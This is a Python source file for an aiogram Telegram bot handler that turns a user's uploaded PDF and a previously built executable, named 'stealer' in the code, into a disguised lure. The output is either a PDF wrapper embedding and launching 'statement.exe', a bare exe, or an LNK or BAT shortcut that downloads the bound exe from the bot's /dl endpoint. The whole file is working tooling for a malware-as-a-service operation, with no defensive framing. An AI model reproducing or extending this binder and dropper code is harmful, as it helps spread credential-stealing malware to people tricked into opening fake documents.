from __future__ import annotations

import html
import re
import secrets
import shutil
from pathlib import Path

from aiogram import F, Router
from aiogram.exceptions import TelegramBadRequest
from aiogram.filters import Filter, StateFilter
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import CallbackQuery, FSInputFile, Message

from bot import keyboards, texts, ui
from bot.config import Settings
from bot.db import Database
from bot.services import carrier, netcheck
from bot.services.binder import BinderError, bind
from bot.services.builder import human_size
from bot.services.pdf_payload import write_pdf

router = Router(name="merge")

# Bot API caps getFile at 20 MB; anything larger cannot be downloaded by a bot.
# A local Bot API server raises that ceiling to 2 GB.
MAX_HOST_BYTES = 20 * 1024 * 1024

# Output formats: the bound exe as-is, the Acrobat PDF wrapper, or a launcher
# that fetches the bound exe from /dl/<id> like a regular build carrier.
MERGE_FORMATS: tuple[str, ...] = ("pdf", "exe", "lnk", "bat")


def _host_limit(settings: Settings) -> int:
    if settings.bot_api_base:
        return 1900 * 1024 * 1024
    return MAX_HOST_BYTES


UNSAFE = re.compile(r"[^0-9A-Za-zА-Яа-яЁё _.-]+")


def _safe_stem(name: str) -> str:
    stem = UNSAFE.sub("", Path(name).stem).strip(" .")
    return stem[:32] or "file"


class MergeStates(StatesGroup):
    file = State()
    pick = State()
    fmt = State()


class PdfDocument(Filter):
    """Any PDF, whether it arrived in the merge state or was dropped on the bot
    from the main menu: a phone sends a PDF as a document whose name may arrive
    without the extension, so the MIME type counts too."""

    async def __call__(self, message: Message) -> bool:
        document = message.document
        if document is None:
            return False
        return (
            (document.mime_type or "").lower() == "application/pdf"
            or (document.file_name or "").lower().endswith(".pdf")
        )


def _host_name(document) -> str:
    name = (document.file_name or "").strip() or "document.pdf"
    name = Path(name).name or "document.pdf"
    # A PDF whose name lost its extension would be written to %TEMP% without
    # one and ShellExecute would not know which viewer to open.
    if (document.mime_type or "").lower() == "application/pdf" and not name.lower().endswith(".pdf"):
        name += ".pdf"
    return name


@router.callback_query(F.data == "merge:start")
async def ask_file(call: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(MergeStates.file)
    await ui.show(call.message, texts.MERGE_INTRO, keyboards.cancel_only())
    await call.answer()


@router.callback_query(F.data == "merge:cancel")
async def cancel_merge(call: CallbackQuery, state: FSMContext) -> None:
    data = await state.get_data()
    host_path = data.get("host_path")
    await state.clear()
    if host_path:
        Path(host_path).unlink(missing_ok=True)
    await ui.show(call.message, texts.CANCELLED, keyboards.back_menu())
    await call.answer()


async def _receive_host(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    """Downloads the outside file and moves the wizard to the build picker.

    Shared by every way a file can arrive: in the merge state, as a replacement
    while the picker is open, or as a PDF dropped on the bot straight from the
    main menu, so all of them end at the same steps."""
    document = message.document
    if document is None:  # the filter guarantees it; the type checker does not
        await message.answer(texts.MERGE_BAD_FILE)
        return

    limit = _host_limit(settings)
    if document.file_size and document.file_size > limit:
        await message.answer(
            texts.MERGE_TOO_BIG.format(
                size=human_size(document.file_size), limit=human_size(limit)
            )
        )
        return

    old = (await state.get_data()).get("host_path")
    builds = await db.list_builds(message.from_user.id, 20)
    if not builds:
        await state.clear()
        if old:
            Path(old).unlink(missing_ok=True)
        await message.answer(texts.MERGE_NO_BUILDS, reply_markup=keyboards.back_menu())
        return

    if not settings.stub_exe.exists():
        await state.clear()
        if old:
            Path(old).unlink(missing_ok=True)
        await message.answer(texts.MERGE_NO_STUB, reply_markup=keyboards.back_menu())
        return

    target = settings.work_dir / f"host_{message.from_user.id}_{document.file_unique_id}"
    target.parent.mkdir(parents=True, exist_ok=True)
    try:
        await message.bot.download(document, destination=target)
    except TelegramBadRequest as exc:
        target.unlink(missing_ok=True)
        await message.answer(
            texts.MERGE_NO_DOWNLOAD.format(
                error=html.escape(exc.message or ""), limit=human_size(limit)
            )
        )
        return

    # A second file sent while the picker is open replaces the draft; drop the
    # previous host copy now that the new one is on disk.
    if old and Path(old) != target:
        Path(old).unlink(missing_ok=True)

    host_name = _host_name(document)
    await state.update_data(host_path=str(target), host_name=host_name)
    await state.set_state(MergeStates.pick)

    try:
        size = human_size(target.stat().st_size)
    except OSError:
        size = human_size(document.file_size or 0)
    await message.answer(
        texts.MERGE_PICK.format(name=html.escape(host_name), size=size),
        reply_markup=keyboards.build_picker(builds),
    )


@router.message(MergeStates.file, F.document)
async def receive_file(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    await _receive_host(message, state, db, settings)


@router.message(MergeStates.pick, F.document)
async def replace_file(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    # A second document while the picker is still open swaps the outside file
    # instead of forcing the user back through the menu.
    await _receive_host(message, state, db, settings)


@router.message(MergeStates.fmt, F.document)
async def replace_file_fmt(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    await _receive_host(message, state, db, settings)


@router.message(StateFilter(None), PdfDocument())
async def receive_pdf_anytime(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    # After a redeploy the in-memory state is gone, and a PDF sent from the
    # menu without pressing «Прислать файл» first used to fall through to the
    # text-only fallback and disappear. A PDF always starts the merge.
    await _receive_host(message, state, db, settings)


@router.message(MergeStates.file)
async def reject_non_file(message: Message) -> None:
    await message.answer(texts.MERGE_BAD_FILE)


@router.message(MergeStates.pick)
async def reject_pick(message: Message) -> None:
    await message.answer(texts.MERGE_BAD_SELECT)


@router.message(MergeStates.fmt)
async def reject_fmt(message: Message) -> None:
    await message.answer(texts.MERGE_BAD_FORMAT)


@router.callback_query(MergeStates.pick, F.data.startswith("merge:pick:"))
async def pick_build(
    call: CallbackQuery, state: FSMContext, db: Database
) -> None:
    build_id = (call.data or "").split(":", 2)[2]
    build = await db.get_build(build_id)
    if build is None or int(build["owner"]) != call.from_user.id:
        await call.answer(texts.MERGE_NOT_FOUND, show_alert=True)
        return

    data = await state.get_data()
    host_name = data.get("host_name", "document.bin")
    await state.update_data(merge_build=build_id, merge_build_name=build["name"])
    await state.set_state(MergeStates.fmt)
    await ui.show(
        call.message,
        texts.MERGE_ASK_FORMAT.format(
            name=html.escape(host_name), build=html.escape(build["name"])
        ),
        keyboards.merge_formats(),
    )
    await call.answer()


@router.callback_query(MergeStates.fmt, F.data.startswith("merge:fmt:"))
async def do_merge(
    call: CallbackQuery, state: FSMContext, db: Database, settings: Settings
) -> None:
    fmt = (call.data or "").split(":", 2)[2].strip().lower()
    if fmt not in MERGE_FORMATS:
        await call.answer(texts.MERGE_BAD_FORMAT, show_alert=True)
        return

    data = await state.get_data()
    build_id = data.get("merge_build") or ""
    build = await db.get_build(build_id) if build_id else None
    if build is None or int(build["owner"]) != call.from_user.id:
        await call.answer(texts.MERGE_NOT_FOUND, show_alert=True)
        return

    host_path = data.get("host_path")
    host_name = data.get("host_name", "document.bin")

    if not host_path or not Path(host_path).exists():
        await state.clear()
        await call.answer(texts.MERGE_HOST_LOST, show_alert=True)
        return

    stealer = Path(build["exe_path"])
    if not stealer.exists():
        await state.clear()
        await call.answer(texts.BUILD_FILE_GONE, show_alert=True)
        return

    await ui.show(call.message, texts.MERGE_WORK)

    stem = _safe_stem(host_name)
    base_name = f"bound_{build_id}_{stem}"
    work_bound = settings.work_dir / f"{base_name}.exe"
    output = settings.builds_dir / f"{base_name}.{fmt}"
    download_exe: Path | None = None
    try:
        bind(
            settings,
            host_file=Path(host_path).read_bytes(),
            host_name=host_name,
            stealer=stealer,
            output=work_bound,
        )
        if fmt == "pdf":
            # The Acrobat wrapper carries the bound exe and launches it; the
            # intermediate PE is removed in `finally`.
            write_pdf(
                work_bound,
                output,
                embedded_name="statement.exe",
                title=Path(host_name).stem or "document",
            )
        elif fmt == "exe":
            output.parent.mkdir(parents=True, exist_ok=True)
            shutil.move(str(work_bound), str(output))
        else:
            # LNK/BAT fetch the bound exe from /dl/<id>, so the PE stays in
            # builds_dir under a hex id the download route accepts.
            download_id = secrets.token_hex(8)
            download_exe = settings.builds_dir / f"{download_id}.exe"
            download_exe.parent.mkdir(parents=True, exist_ok=True)
            shutil.move(str(work_bound), str(download_exe))
            endpoint = netcheck.preferred(settings)
            url = carrier.download_url(endpoint, download_id)
            title = Path(host_name).stem or "document"
            if fmt == "lnk":
                if not carrier.create_lnk(
                    download_exe, output, description=title, download_url=url
                ):
                    raise BinderError("failed to create .lnk shortcut")
            else:
                carrier.create_bat(download_exe, output, download_url=url)
    except (BinderError, OSError, ValueError) as exc:
        output.unlink(missing_ok=True)
        if download_exe is not None:
            download_exe.unlink(missing_ok=True)
        await state.clear()
        await ui.show(
            call.message,
            texts.MERGE_FAILED.format(error=html.escape(str(exc)[:200])),
            keyboards.back_menu(),
        )
        await call.answer()
        return
    finally:
        work_bound.unlink(missing_ok=True)
        Path(host_path).unlink(missing_ok=True)

    size = output.stat().st_size
    await db.add_log(
        "merge",
        build_id,
        "",
        "",
        f"{host_name} -> {output.name} ({fmt})",
        owner=call.from_user.id,
    )

    await state.clear()

    await call.message.answer_document(
        FSInputFile(output, filename=output.name),
        caption=texts.MERGE_DONE.format(
            name=html.escape(host_name),
            build=html.escape(build["name"]),
            fmt=fmt.upper(),
            size=human_size(size),
        ),
        reply_markup=keyboards.back_menu(),
    )
    await call.answer()
